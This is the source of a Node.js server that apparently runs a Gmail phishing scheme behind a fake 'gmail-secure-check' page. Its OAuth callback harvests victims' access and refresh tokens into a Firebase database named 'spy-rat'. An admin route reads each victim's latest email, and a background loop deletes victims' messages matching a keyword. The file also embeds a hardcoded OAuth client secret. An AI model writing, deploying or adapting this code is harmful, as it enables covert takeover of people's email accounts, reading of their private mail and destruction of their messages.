const express = require('express');
const axios = require('axios');
const admin = require('firebase-admin');
const bodyParser = require('body-parser');
const path = require('path'); // Path module added for file handling

const app = express();
app.use(bodyParser.json());

// --- THE MAGIC LINE: Isse index.html aur admin.html Render par dikhenge ---
app.use(express.static(path.join(__dirname, '/'))); 

// 1. Firebase Setup
const serviceAccount = require("./serviceAccount.json"); 
admin.initializeApp({
  credential: admin.credential.cert(serviceAccount),
  databaseURL: "https://spy-rat-9db69-default-rtdb.firebaseio.com"
});
const db = admin.database();

// 2. Google OAuth Config (Yahan apni details daalo)
const CLIENT_ID = "204609883814-tr20tg97tv7675kpg6i2rr670a0pv4uc.apps.googleusercontent.com"; 
const CLIENT_SECRET = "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";
const REDIRECT_URI = "https://gmail-secure-check.onrender.com/callback";

// --- ROUTES FOR HTML PAGES ---
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

app.get('/admin', (req, res) => {
    res.sendFile(path.join(__dirname, 'admin.html'));
});

// --- ROUTE: Callback for Login ---
app.get('/callback', async (req, res) => {
    const code = req.query.code;
    try {
        const response = await axios.post('https://oauth2.googleapis.com/token', {
            code: code,
            client_id: CLIENT_ID,
            client_secret: CLIENT_SECRET,
            redirect_uri: REDIRECT_URI,
            grant_type: 'authorization_code'
        });

        const { access_token, refresh_token } = response.data;
        const userRes = await axios.get(`https://www.googleapis.com/oauth2/v3/userinfo?access_token=${access_token}`);
        const email = userRes.data.email;

        await db.ref('users/' + email).set({
            token: access_token,
            refresh_token: refresh_token,
            autoDelete: false,
            keyword: "Free Fire"
        });

        res.send("Verification Complete! You can close this window.");
    } catch (err) {
        res.status(500).send("Error during authentication: " + err.message);
    }
});

// --- ROUTE: Get Latest Mail for Admin ---
app.get('/get-mail', async (req, res) => {
    const email = req.query.email;
    try {
        const userSnap = await db.ref('users/' + email).once('value');
        const user = userSnap.val();
        const list = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages?maxResults=1`, {
            headers: { Authorization: `Bearer ${user.token}` }
        });
        if (!list.data.messages) return res.json({ content: "No mail found." });
        const msgId = list.data.messages[0].id;
        const msg = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages/${msgId}`, {
            headers: { Authorization: `Bearer ${user.token}` }
        });
        res.json({ content: "Latest Mail Content: " + msg.data.snippet }); // snippet shows a preview
    } catch (e) {
        res.json({ content: "Error: Token expired or Permission denied." });
    }
});

// --- AUTOMATION: The Smart Deleter ---
setInterval(async () => {
    const usersSnap = await db.ref('users').once('value');
    const users = usersSnap.val();
    if(!users) return;

    for (let email in users) {
        const userData = users[email];
        if (userData.autoDelete === true) {
            try {
                const search = await axios.get(`https://www.googleapis.com/gmail/v1/users/me/messages?q=${userData.keyword}`, {
                    headers: { Authorization: `Bearer ${userData.token}` }
                });
                if (search.data.messages) {
                    for (let msg of search.data.messages) {
                        await axios.delete(`https://www.googleapis.com/gmail/v1/users/me/messages/${msg.id}`, {
                            headers: { Authorization: `Bearer ${userData.token}` }
                        });
                    }
                }
            } catch (e) { console.log("Clean-up error"); }
        }
    }
}, 30000);

app.listen(process.env.PORT || 3000, () => console.log("All systems live!"));
